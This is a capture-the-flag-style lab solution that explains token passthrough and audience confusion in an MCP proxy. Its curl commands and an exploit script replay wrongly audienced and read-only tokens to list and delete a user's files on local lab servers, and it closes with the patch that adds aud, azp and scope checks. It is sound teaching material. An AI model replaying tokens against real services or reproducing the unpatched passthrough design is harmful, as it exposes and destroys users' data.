# Solution — Lab 22.2 Token passthrough and audience confusion in an MCP proxy

> **Spoiler warning.** This is the full answer. Try the steps and the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–40 minutes.
> **Where to run it:** every command below runs from the lab directory
> `modules/22-agent-identity-authz/labs/mcp-token-passthrough/` on Linux, macOS, or inside
> `make lab-shell`. You need `python3` (stdlib only) and `curl`.

---

## 1. The bug in one paragraph

`vulnerable/servers.py` runs two HTTP services: `files-mcp` (the MCP proxy, class `Proxy`) and
`files-api` (the upstream, class `Upstream`). Both call `tokens.verify()`, which checks only the
HMAC signature and `exp`. **Neither checks `aud`** (who the token was minted for), and the
upstream never checks `scope` (what the token allows). On top of
that, `Proxy.do_POST` forwards the client's bearer token unchanged to `files-api`
(`headers={"Authorization": "Bearer " + tok}  # VULN: passthrough`). The result is two holes:
(1) a token Alice gave to a *different* MCP server (`notes-mcp`) is accepted by `files-mcp`, and
(2) because `files-api` must accept whatever tokens the proxy forwards, a token meant for
`files-mcp` also works directly against `files-api`, including `DELETE`, which the proxy never
exposes. And (3) because `files-api` ignores `scope`, even a correctly audienced, read-only
token can `DELETE`. A valid signature proves the IdP issued the token; it says nothing about *where* the
token is meant to be used.

## 2. Background you need

- **JWT access token claims** (RFC 9068): `iss` (issuer), `sub` (user), `aud` (the resource
  server the token is for), `azp` (the client that obtained it), `scope`, `exp`, and `act`
  (RFC 8693: who is acting on the user's behalf).
- **Audience** is how a token says "I am only valid at X". Every resource server must reject
  tokens whose `aud` isn't itself. RFC 8707 resource indicators are how a client asks the IdP
  for a token with a specific `aud`.
- **Token passthrough** = a middle service forwarding the token it received to the next hop.
  The MCP Authorization spec forbids it: the MCP server must get its *own* token for the
  upstream (for example by RFC 8693 token exchange).
- `/idp/issue` on the upstream port is a **test fixture** that stands in for "an OAuth flow
  finished and the IdP handed out this token". It is not the bug.

Read [Module 22 README §5 "MCP authorization and token passthrough"](../../README.md#5-mcp-authorization-and-token-passthrough-lab-222)
and the pitfall box at the end of §5.3.

```
 VULNERABLE: the same token travels every hop, and nobody asks "was this minted for me?"

  attacker with a notes-mcp token ──T(aud=notes-mcp)──► files-mcp ──T──► files-api  → Alice's files
  attacker with a leaked files-mcp token ─────────────T(aud=files-mcp)──► files-api  → DELETE f1
  attacker with files-mcp's own read-only T2 ──T(aud=files-api, scope=files:read)──► files-api  → DELETE f2
```

## 3. Step-by-step walkthrough

### Step 1 — Run the automated test once

```bash
bash test.sh
```
Real output:
```
attack 1 (notes-mcp token at files-mcp): {"jsonrpc": "2.0", "id": 1, "result": {"content": [{"type": "text", "text": "[{\"id\": \"f1\", \"owner\": \"alice\", \"name\": \"salaries.xlsx\"}, {\"id\": \"f2
attack 2 (files-mcp token directly at files-api, DELETE): 200
attack 3 (files-mcp's scope=files:read upstream token, DELETE): 200
EXPLOIT SUCCEEDED: audience confusion through the proxy; proxy bypass: direct upstream DELETE with the MCP server's token; scope ignored: DELETE with a files:read token
attack 1 (notes-mcp token at files-mcp): {"http_error": 401}
attack 2 (files-mcp token directly at files-api, DELETE): 401
attack 3 (files-mcp's scope=files:read upstream token, DELETE): 403
EXPLOIT FAILED: every hop rejected tokens not minted for it, and files-api enforced scope
TEST PASS
```
**What it means:** the first four lines are the exploit against the vulnerable pair
(ports 22222/22223); all three attacks work. The next four are the same exploit against the
patched pair (22224/22225): attacks 1 and 2 get `401` (wrong audience), attack 3 gets `403`
(right audience and client, but `files:read` can't delete). Now reproduce each attack by hand so you see
what is going on.

### Step 2 — Start the vulnerable servers

```bash
python3 vulnerable/servers.py 22222 22223 &
P=$!
```
One process starts `files-api` on **22223** (in a background thread) and `files-mcp` on
**22222**. `$P` holds the PID so you can stop it later.

### Step 3 — Get a token Alice issued to a *different* MCP server

Alice also connected a sketchy `notes-mcp` server. Its operator therefore holds a token with
`aud=notes-mcp`. Simulate that with the IdP fixture:

```bash
T=$(curl -s "http://127.0.0.1:22223/idp/issue?sub=alice&aud=notes-mcp&client=notes-mcp" \
     | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
echo "$T"
echo "$T" | cut -d. -f2 | python3 -c 'import sys,base64;s=sys.stdin.read().strip();print(base64.urlsafe_b64decode(s+"="*(-len(s)%4)).decode())'
```
Real output:
```
eyJhbGciOiAi...(header).eyJpc3MiOiJp...(payload).jzzK...(signature)   <- shortened here; yours prints in full
{"iss":"idp","sub":"alice","aud":"notes-mcp","azp":"notes-mcp","scope":"files:read","exp":1798060822}
```
**What it means:** a JWT is three base64url parts, `header.payload.signature`. The second
command decodes the payload. Note `"aud":"notes-mcp"`: this token was minted for the notes
server, not for `files-mcp`. (Your `exp` and signature will differ.)

### Step 4 — Attack 1: replay it at `files-mcp`

```bash
curl -s -X POST http://127.0.0.1:22222/mcp -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"list_files","arguments":{}}}'; echo
```
Real output:
```
{"jsonrpc": "2.0", "id": 1, "result": {"content": [{"type": "text", "text": "[{\"id\": \"f1\", \"owner\": \"alice\", \"name\": \"salaries.xlsx\"}, {\"id\": \"f2\", \"owner\": \"alice\", \"name\": \"roadmap.md\"}]"}]}}
```
**What it means:** the operator of `notes-mcp` just listed Alice's files through `files-mcp`.

**Under the hood:**
```
 curl ──POST /mcp, Bearer T(aud=notes-mcp)──► Proxy.do_POST
                                               tokens.verify(tok)   ✔ signature ok, not expired
                                               (no aud check)
                                               method == list_files ✔
                                               urlopen(UPSTREAM/files, Bearer T)  ← same token
                                                          │
                                                          ▼
                                               Upstream.claims() → tokens.verify ✔ (no aud check)
                                               return files where owner == claims["sub"] ("alice")
```

The proxy does have *one* policy: it only exposes `list_files`. Check it:
```bash
curl -s -X POST http://127.0.0.1:22222/mcp -H "Authorization: Bearer $T" \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"delete_file","arguments":{}}}'; echo
```
Real output:
```
{"jsonrpc": "2.0", "id": 2, "error": {"code": -32601, "message": "only list_files is exposed"}}
```
Keep that in mind for the next step: this policy lives only in the proxy.

### Step 5 — Attack 2: skip the proxy and DELETE at `files-api`

Now suppose a token for `aud=files-mcp` leaks (proxy logs, a malicious proxy operator). Call
the upstream directly:

```bash
L=$(curl -s "http://127.0.0.1:22223/idp/issue?sub=alice&aud=files-mcp" \
     | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
curl -s -X DELETE http://127.0.0.1:22223/files/f1 -H "Authorization: Bearer $L" -w ' HTTP %{http_code}\n'
curl -s http://127.0.0.1:22223/files -H "Authorization: Bearer $L"; echo
```
Real output:
```
{"deleted": "f1"} HTTP 200
[{"id": "f2", "owner": "alice", "name": "roadmap.md"}]
```
**What it means:** `salaries.xlsx` is gone. The proxy's "read-only" promise was decorative:
the upstream trusted every IdP-signed token, so anybody holding the proxy's token can do
everything the upstream allows, with none of the proxy's logging or limits.

The vulnerable upstream also ignores `scope`. Take a token shaped exactly like the downscoped
upstream token the patched proxy will use later (`aud=files-api`, `azp=files-mcp`,
`scope=files:read`) and delete the other file:
```bash
R=$(curl -s "http://127.0.0.1:22223/idp/issue?sub=alice&aud=files-api&client=files-mcp&scope=files:read" \
     | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
curl -s -X DELETE http://127.0.0.1:22223/files/f2 -H "Authorization: Bearer $R" -w ' HTTP %{http_code}\n'
```
Real output:
```
{"deleted": "f2"} HTTP 200
```
That's attack 3. "Read-only" written in a claim that nobody reads protects nothing.

**Why it has to be this way in the vulnerable design:** because the proxy *forwards* tokens
with `aud=files-mcp`, `files-api` cannot reject them without breaking the proxy. Passthrough
forces the upstream to accept tokens that were never meant for it.

### Step 6 — Stop the vulnerable servers

```bash
kill $P
```
(The deletion lived in memory, so it's undone the next time you start the server.)

### Step 7 — Repeat against the patched servers

```bash
python3 patched/servers.py 22224 22225 &
P=$!
iss(){ curl -s "http://127.0.0.1:22225/idp/issue?$1" | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])'; }

T=$(iss "sub=alice&aud=notes-mcp&client=notes-mcp")
curl -s -i -X POST http://127.0.0.1:22224/mcp -H "Authorization: Bearer $T" \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"list_files","arguments":{}}}'
```
Real output (Date header removed):
```
HTTP/1.0 401 Unauthorized
Server: BaseHTTP/0.6 Python/3.13.18
WWW-Authenticate: Bearer error="invalid_token", resource_metadata="http://127.0.0.1/.well-known/oauth-protected-resource"
Content-Length: 0
```
**What it means:** attack 1 is dead. The proxy saw `aud=notes-mcp`, not `files-mcp`, and
answered `401` with a `WWW-Authenticate` header pointing at protected-resource metadata
(RFC 9728). That header is how a real MCP client discovers which authorization server to ask
for a correct token.

The legitimate flow still works:
```bash
G=$(iss "sub=alice&aud=files-mcp")
curl -s -X POST http://127.0.0.1:22224/mcp -H "Authorization: Bearer $G" \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"list_files","arguments":{}}}'; echo
```
Real output:
```
{"jsonrpc": "2.0", "id": 1, "result": {"content": [{"type": "text", "text": "[{\"id\": \"f1\", \"owner\": \"alice\", \"name\": \"salaries.xlsx\"}, {\"id\": \"f2\", \"owner\": \"alice\", \"name\": \"roadmap.md\"}]"}]}}
```

Attack 2, and even a correctly-audienced upstream token obtained by the wrong client:
```bash
curl -s -X DELETE http://127.0.0.1:22225/files/f1 -H "Authorization: Bearer $G" -w ' HTTP %{http_code}\n'
F=$(iss "sub=alice&aud=files-api&client=mcp-host")
curl -s http://127.0.0.1:22225/files -H "Authorization: Bearer $F" -w ' HTTP %{http_code}\n'
kill $P
```
Real output:
```
{"error": "invalid_token"} HTTP 401
{"error": "invalid_token"} HTTP 401
```
**What it means:** the first line is attack 2: `aud=files-mcp` is not `files-api`, so it's
refused. The second shows the `azp` check: a token with the right audience but obtained by
`mcp-host` (Alice's MCP client, not `files-mcp`) is also refused, because only clients in
`ALLOWED_UPSTREAM_CLIENTS = {"files-mcp"}` may call the API.

Attack 3: the downscoped T2 that `exchange_for_upstream()` mints (`aud=files-api`,
`azp=files-mcp`, `scope=files:read`). It passes the audience and client checks, so it can
list, but `DELETE` now hits the scope check. For contrast, a token from the same client with
`scope=files:delete` can delete but can't list:
```bash
python3 patched/servers.py 22224 22225 &
P=$!
T2=$(iss "sub=alice&aud=files-api&client=files-mcp&scope=files:read")
curl -s http://127.0.0.1:22225/files -H "Authorization: Bearer $T2" -w ' HTTP %{http_code}\n'
curl -s -i -X DELETE http://127.0.0.1:22225/files/f2 -H "Authorization: Bearer $T2"; echo
W=$(iss "sub=alice&aud=files-api&client=files-mcp&scope=files:delete")
curl -s http://127.0.0.1:22225/files -H "Authorization: Bearer $W" -w ' HTTP %{http_code}\n'
curl -s -X DELETE http://127.0.0.1:22225/files/f2 -H "Authorization: Bearer $W" -w ' HTTP %{http_code}\n'
kill $P
```
Real output (Date header removed):
```
[{"id": "f1", "owner": "alice", "name": "salaries.xlsx"}, {"id": "f2", "owner": "alice", "name": "roadmap.md"}] HTTP 200
HTTP/1.0 403 Forbidden
Server: BaseHTTP/0.6 Python/3.13.18
WWW-Authenticate: Bearer error="insufficient_scope", scope="files:delete files:write"
Content-Type: application/json
Content-Length: 78

{"error": "insufficient_scope", "required_any_of": "files:delete files:write"}

{"error": "insufficient_scope", "required_any_of": "files:read"} HTTP 403
{"deleted": "f2"} HTTP 200
```
**What it means:** `403` (not `401`) is the right answer: the token is valid, it just doesn't
grant this action. The `WWW-Authenticate` header tells a real client which scope it would need
(RFC 6750 §3.1). Each method has its own requirement, so a delete-only token can't read either.

```
 PATCHED
  host ──T1(aud=files-mcp)──► files-mcp  check aud == "files-mcp"
                                 │ exchange_for_upstream(T1 claims) → T2
                                 ▼
                              files-api ◄── T2(aud=files-api, azp=files-mcp, act=files-mcp,
                                               scope=files:read, exp=+300s)
                              check aud == "files-api" and azp ∈ {"files-mcp"}
                              check scope: GET needs files:read; DELETE needs files:write|files:delete
```

## 4. The exploit, explained line by line

`exploit/exploit.py` takes the proxy URL and the upstream URL.

```python
def issue(aud, client="mcp-host", scope="files:read"):
    return json.load(urllib.request.urlopen(f"{upstream}/idp/issue?sub=alice&aud={aud}&client={client}&scope={scope}"))["access_token"]
```
Asks the fixture IdP for a token for Alice with a chosen audience and client. This is what an
attacker who *already holds* such a token would have; it is not itself the attack.

```python
ok = mcp_call(issue("files-mcp"), "list_files")
assert "salaries" in json.dumps(ok), f"functional regression: {ok}"
```
Sanity check: the legitimate path must keep working on both versions. A "patch" that breaks
everything would otherwise look like a pass.

```python
r1 = mcp_call(issue("notes-mcp", client="notes-mcp"), "list_files")
if "salaries" in json.dumps(r1):
    wins.append("audience confusion through the proxy")
```
**Attack 1.** Sends a `notes-mcp` token to `files-mcp`. If Alice's file names come back, the
proxy accepted a token minted for someone else.

```python
leaked = issue("files-mcp")
req = urllib.request.Request(upstream + "/files/f1", method="DELETE", headers={"Authorization": "Bearer " + leaked})
...
if code == 200:
    wins.append("proxy bypass: direct upstream DELETE with the MCP server's token")
```
**Attack 2.** Takes a token meant for the proxy and uses it directly at the upstream, with a
method the proxy never exposes.

```python
read_only = issue("files-api", client="files-mcp", scope="files:read")
req = urllib.request.Request(upstream + "/files/f2", method="DELETE", headers={"Authorization": "Bearer " + read_only})
...
if code3 == 200:
    wins.append("scope ignored: DELETE with a files:read token")
```
**Attack 3.** Uses a token with exactly the claims `exchange_for_upstream()` puts in T2: right
audience, right client, read-only scope. It models files-mcp's own upstream token leaking, or
files-mcp itself being compromised. Only a scope check can stop it. It targets `f2` because
attack 2 already removed `f1` on the vulnerable server.

```python
if wins:
    print("EXPLOIT SUCCEEDED:", "; ".join(wins)); sys.exit(0)
print("EXPLOIT FAILED: every hop rejected tokens not minted for it"); sys.exit(1)
```
Any attack is enough to count as success. The patch has to stop all three.

## 5. The fix, explained

```diff
+ALLOWED_UPSTREAM_CLIENTS = {"files-mcp"}
+REQUIRED_SCOPES = {"GET": {"files:read"}, "DELETE": {"files:write", "files:delete"}}  # any one of
+MCP_RESOURCE = "files-mcp"

 class Upstream(Base):
     def claims(self):
         try:
-            return tokens.verify(self.bearer())        # VULN: signature + exp only; no aud/azp
+            c = tokens.verify(self.bearer())
         except Exception:
             return None
+        if c.get("aud") != "files-api" or c.get("azp") not in ALLOWED_UPSTREAM_CLIENTS:
+            return None                                  # PATCH: audience + authorized party
+        return c
+
+    def require_scope(self, c) -> bool:
+        granted = set(str(c.get("scope", "")).split())
+        if granted & REQUIRED_SCOPES.get(self.command, set()):
+            return True
+        ...  # 403 + WWW-Authenticate: Bearer error="insufficient_scope", scope="..."
+        return False
+
     def do_GET(self):
         ...
+        if not self.require_scope(c):                    # PATCH: scope checked on GET too
+            return
         ...
     def do_DELETE(self):
         ...
+        if not self.require_scope(c):                    # PATCH: files:read can't delete
+            return

+def exchange_for_upstream(client_claims: dict) -> str:
+    return tokens.mint({"iss": "idp", "sub": client_claims["sub"], "aud": "files-api", "azp": "files-mcp",
+                        "act": {"sub": "files-mcp"}, "scope": "files:read",
+                        "exp": int(time.time()) + 300})

 class Proxy(Base):
     def do_POST(self):
         ...
-            tokens.verify(tok)                          # VULN: no audience check
+            c = tokens.verify(tok)
         ...
+        if c.get("aud") != MCP_RESOURCE:                 # PATCH: token must be FOR us
+            self.send_response(401)
+            self.send_header("WWW-Authenticate", 'Bearer error="invalid_token", '
+                             'resource_metadata="http://127.0.0.1/.well-known/oauth-protected-resource"')
+            ...
+            return
         ...
-        up = urllib.request.Request(UPSTREAM + "/files", headers={"Authorization": "Bearer " + tok})  # VULN: passthrough
+        upstream_tok = exchange_for_upstream(c)          # PATCH: our own token, never T1
+        up = urllib.request.Request(UPSTREAM + "/files", headers={"Authorization": "Bearer " + upstream_tok})
```

Why each change closes a hole:

| Change | Closes |
|---|---|
| Proxy checks `aud == "files-mcp"` | Attack 1: a `notes-mcp` token is now worthless at `files-mcp`. |
| Proxy stops forwarding T1 and uses `exchange_for_upstream()` | Removes the reason the upstream had to accept proxy-audience tokens. |
| Upstream checks `aud == "files-api"` | Attack 2: a leaked proxy token can't be replayed at the API. |
| Upstream checks `azp ∈ {"files-mcp"}` | Even an `aud=files-api` token is only accepted from the known caller, so the upstream knows which client is in front of it. |
| Upstream checks `scope` on every method (`REQUIRED_SCOPES`) | Attack 3: T2 says `files:read`, so `DELETE` gets `403 insufficient_scope`. The proxy's "read-only" promise now holds even if T2 leaks or files-mcp is compromised. |
| T2 carries `act={"sub":"files-mcp"}` and a 5-minute `exp` | Attribution ("files-mcp acted for alice") and a short replay window. |

`exchange_for_upstream()` is a stand-in: in production it's an RFC 8693 request to the IdP,
authenticated with `files-mcp`'s own client credentials. The lab mints locally to stay
stdlib-only.

**What it still does NOT cover:**
- Scope is enforced per HTTP method, not per file or per field. A finer policy (for example
  "only files you created through this client") needs resource-level authorization too.
- A malicious `files-mcp` operator can still read anything `files:read` allows for any user who
  connects.
- Bearer tokens are still replayable within their audience and TTL. Sender-constrain them with
  DPoP or mTLS.
- HS256 means every service holding `KEY` can *mint* tokens. Production uses asymmetric keys
  and JWKS so resource servers can verify but not mint.
- `iss` and token type (`typ: at+jwt`) aren't checked either.

## 6. Verify

```bash
bash test.sh
```
Real output:
```
attack 1 (notes-mcp token at files-mcp): {"jsonrpc": "2.0", "id": 1, "result": {"content": [{"type": "text", "text": "[{\"id\": \"f1\", \"owner\": \"alice\", \"name\": \"salaries.xlsx\"}, {\"id\": \"f2
attack 2 (files-mcp token directly at files-api, DELETE): 200
attack 3 (files-mcp's scope=files:read upstream token, DELETE): 200
EXPLOIT SUCCEEDED: audience confusion through the proxy; proxy bypass: direct upstream DELETE with the MCP server's token; scope ignored: DELETE with a files:read token
attack 1 (notes-mcp token at files-mcp): {"http_error": 401}
attack 2 (files-mcp token directly at files-api, DELETE): 401
attack 3 (files-mcp's scope=files:read upstream token, DELETE): 403
EXPLOIT FAILED: every hop rejected tokens not minted for it, and files-api enforced scope
TEST PASS
```
`test.sh` requires `EXPLOIT SUCCEEDED` + exit 0 on the vulnerable pair and `EXPLOIT FAILED` +
exit 1 on the patched pair. A crash counts as a failure, not as "exploit failed".

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` | A server from an earlier run is still alive. | `pkill -f servers.py` (or `kill $P`), then retry. |
| `curl: (7) Failed to connect` right after starting | The server hadn't finished binding. | `sleep 1` and retry. |
| Your patch makes the benign check fail (`functional regression`) | You check `aud` at the proxy but still forward T1, so the upstream (now checking `aud=files-api`) rejects it. | Exchange for T2 before calling upstream. |
| Attack 1 fixed, attack 2 still `200` | You only patched the proxy. | Every resource server checks its own `aud` (the hint in LAB.md). |
| Attacks 1 and 2 fixed, attack 3 still `200` | `do_DELETE` checks `aud`/`azp` but not `scope`. | Call the scope check in every handler, keyed on the method. |
| Legit `list_files` now fails with `upstream 403` | You required `files:write` on GET, or `exchange_for_upstream` mints a scope that isn't `files:read`. | GET needs `files:read`; T2 must carry it. |
| Upstream rejects T2 | `azp` in `exchange_for_upstream` isn't in `ALLOWED_UPSTREAM_CLIENTS`, or `aud` typo. | Make them match exactly: `"files-mcp"` / `"files-api"`. |
| Second manual run shows only `f2` | You deleted `f1` earlier in the same server process. | Restart the server; state is in memory. |
| Decoding the JWT gives `Incorrect padding` | base64url drops `=` padding. | Add `"=" * (-len(s) % 4)` as shown in Step 3. |

## 8. Check your understanding

<details><summary>1. The patched proxy checks <code>aud</code>. Why must <code>files-api</code> check it too?</summary>

Because attack 2 never touches the proxy. Every resource server is reachable on its own, so
each one must verify that a token was minted *for it*. A check at one hop protects only that hop.
</details>

<details><summary>2. Why does token passthrough force the upstream to be insecure?</summary>

If the proxy forwards tokens with `aud=files-mcp`, the upstream must accept `aud=files-mcp`
to keep working. Then anyone holding a proxy token can call the upstream directly. Getting a
separate token with `aud=files-api` is what lets the upstream be strict.
</details>

<details><summary>3. What does the <code>azp</code> check add on top of <code>aud</code>?</summary>

`aud` says *where* a token may be used; `azp` says *which client* obtained it. With the `azp`
check, a token for `files-api` that Alice's own MCP host (or any other client) obtained is still
refused, so the API only serves requests that came through `files-mcp`'s policy.
</details>

<details><summary>4. A signature check passed. Name three things it does not prove.</summary>

That the token was issued for this service (`aud`), that the caller is the party it was issued
to (bearer tokens can be replayed; you need DPoP/mTLS), and that it grants this specific action
(`scope`, which the vulnerable upstream ignores entirely, so a `files:read` token could delete).
</details>

<details><summary>5. What should a resource server log when it rejects a token for wrong audience, and why alert on it?</summary>

The reason (`wrong audience`), the token's `aud`, `azp`, `sub` and `iss`. A correctly signed
token showing up at the wrong service is almost never an accident: it usually means a token is
being replayed from another hop.
</details>
